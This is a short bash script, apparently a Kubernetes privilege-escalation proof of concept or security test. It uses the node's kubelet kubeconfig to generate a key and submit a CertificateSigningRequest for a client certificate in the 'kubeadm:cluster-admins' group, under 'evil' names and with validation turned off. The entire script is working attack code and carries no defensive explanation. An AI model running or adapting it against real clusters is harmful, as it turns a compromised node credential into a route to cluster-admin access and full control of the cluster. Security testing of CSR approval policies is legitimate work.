#!/usr/bin/env bash
set -euo pipefail
export KUBECONFIG=/etc/kubernetes/kubelet.conf

SUFFIX="$(date +%s)-$RANDOM"
CSR_NAME="evil-cn-${SUFFIX}"
CN="evil-user-${SUFFIX}"

cat > evil-cn-${SUFFIX}.json <<EOF
{"CN":"${CN}","key":{"algo":"rsa","size":2048},"names":[{"O":"kubeadm:cluster-admins"}]}
EOF
cfssl genkey evil-cn-${SUFFIX}.json | cfssljson -bare evil-cn-${SUFFIX} >/dev/null

cat > evil-cn-${SUFFIX}.yaml <<EOF
apiVersion: certificates.k8s.io/v1
kind: CertificateSigningRequest
metadata:
  name: ${CSR_NAME}
spec:
  groups: ["kubeadm:cluster-admins"]
  request: $(cat evil-cn-${SUFFIX}.csr | base64 -w 0)
  signerName: kubernetes.io/kube-apiserver-client
  usages: ["digital signature","key encipherment","client auth"]
EOF

kubectl create -f evil-cn-${SUFFIX}.yaml --validate=false >/dev/null
echo "[OK] created ${CSR_NAME}"



